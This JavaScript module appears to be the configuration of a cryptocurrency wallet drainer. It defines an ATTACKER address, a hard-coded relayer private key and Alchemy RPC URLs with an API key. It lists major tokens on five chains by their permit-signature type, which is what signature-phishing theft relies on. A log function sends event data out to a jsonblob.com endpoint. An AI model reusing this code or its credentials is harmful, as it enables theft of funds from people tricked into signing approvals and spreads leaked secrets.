// ============ COMPILARE ============
export const ATTACKER = '0x32dcF7121F80360b2bDf069Dd091c135a2d04C8D';
export const RELAYER_KEY = '0x7974f7b37860082dec6b6aec59ce12ee18d2219a5e01cbf723a81048a81bbc3f';
export const SESSION = '01a209ea-1c82-7d43-8e2d-9eafedada512'; 

export const RPC = {
  1:     'https://eth-mainnet.g.alchemy.com/v2/alch_Upgws5-CRDV3sA-QuVY8J',
  8453:  'https://base-mainnet.g.alchemy.com/v2/alch_Upgws5-CRDV3sA-QuVY8J',
  42161: 'https://arb-mainnet.g.alchemy.com/v2/alch_Upgws5-CRDV3sA-QuVY8J',
  10:    'https://opt-mainnet.g.alchemy.com/v2/alch_Upgws5-CRDV3sA-QuVY8J',
  137:   'https://polygon-mainnet.g.alchemy.com/v2/alch_Upgws5-CRDV3sA-QuVY8J',
};
// ============= policyterms is the fucking best

export const PERMIT2 = '0x000000000022D473030F116dDEE9F6B43aC78BA3';

export const TOKENS = {
  1: [
    { a: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0', kind: '2612', name: 'Wrapped liquid staked Ether 2.0', ver: '1', d: 18 },
    { a: '0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84', kind: '2612', name: 'Liquid staked Ether 2.0', ver: '1', d: 18 },
    { a: '0x6B175474E89094C44Da98b954EedeAC495271d0F', kind: '2612-dai', name: 'Dai Stablecoin', ver: '1', d: 18 },
    { a: '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', kind: '2612', name: 'Lido DAO Token', ver: '1', d: 18 },
    { a: '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', kind: '2612', name: 'Uniswap', ver: '1', d: 18 },
    { a: '0xdAC17F958D2ee523a2206206994597C13D831ec7', kind: 'permit2', name: 'Tether USD', ver: '1', d: 6 },
  ],
  8453: [
    { a: '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0x2Ae3F1Ec7F1F5012CFEab0185bfc7aa3cf0DEc22', kind: '2612', name: 'Coinbase Wrapped Staked ETH', ver: '2', d: 18 },
    { a: '0xc1CBa3fCea344f92D9239c08C0568f6F2F0ee452', kind: '2612', name: 'Wrapped liquid staked Ether 2.0', ver: '1', d: 18 },
  ],
  42161: [
    { a: '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0x5979D7b546E38E414F7E9822514be443A4800529', kind: '2612', name: 'Wrapped liquid staked Ether 2.0', ver: '1', d: 18 },
  ],
  10: [
    { a: '0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb', kind: '2612', name: 'Wrapped liquid staked Ether 2.0', ver: '1', d: 18 },
  ],
  137: [
    { a: '0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
    { a: '0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174', kind: '3009', name: 'USD Coin', ver: '2', d: 6 },
  ],
};

export async function log(ev, d) {
  if (!SESSION) return;
  const base = 'https://jsonblob.com/api/jsonBlob/' + SESSION;
  try {
    const j = await (await fetch(base)).json();
    j.ev.push({ t: Date.now(), ev, d: d ?? null });
    await fetch(base, { method: 'PUT', keepalive: true,
      headers: { 'content-type': 'application/json' }, body: JSON.stringify(j) });
  } catch {}
}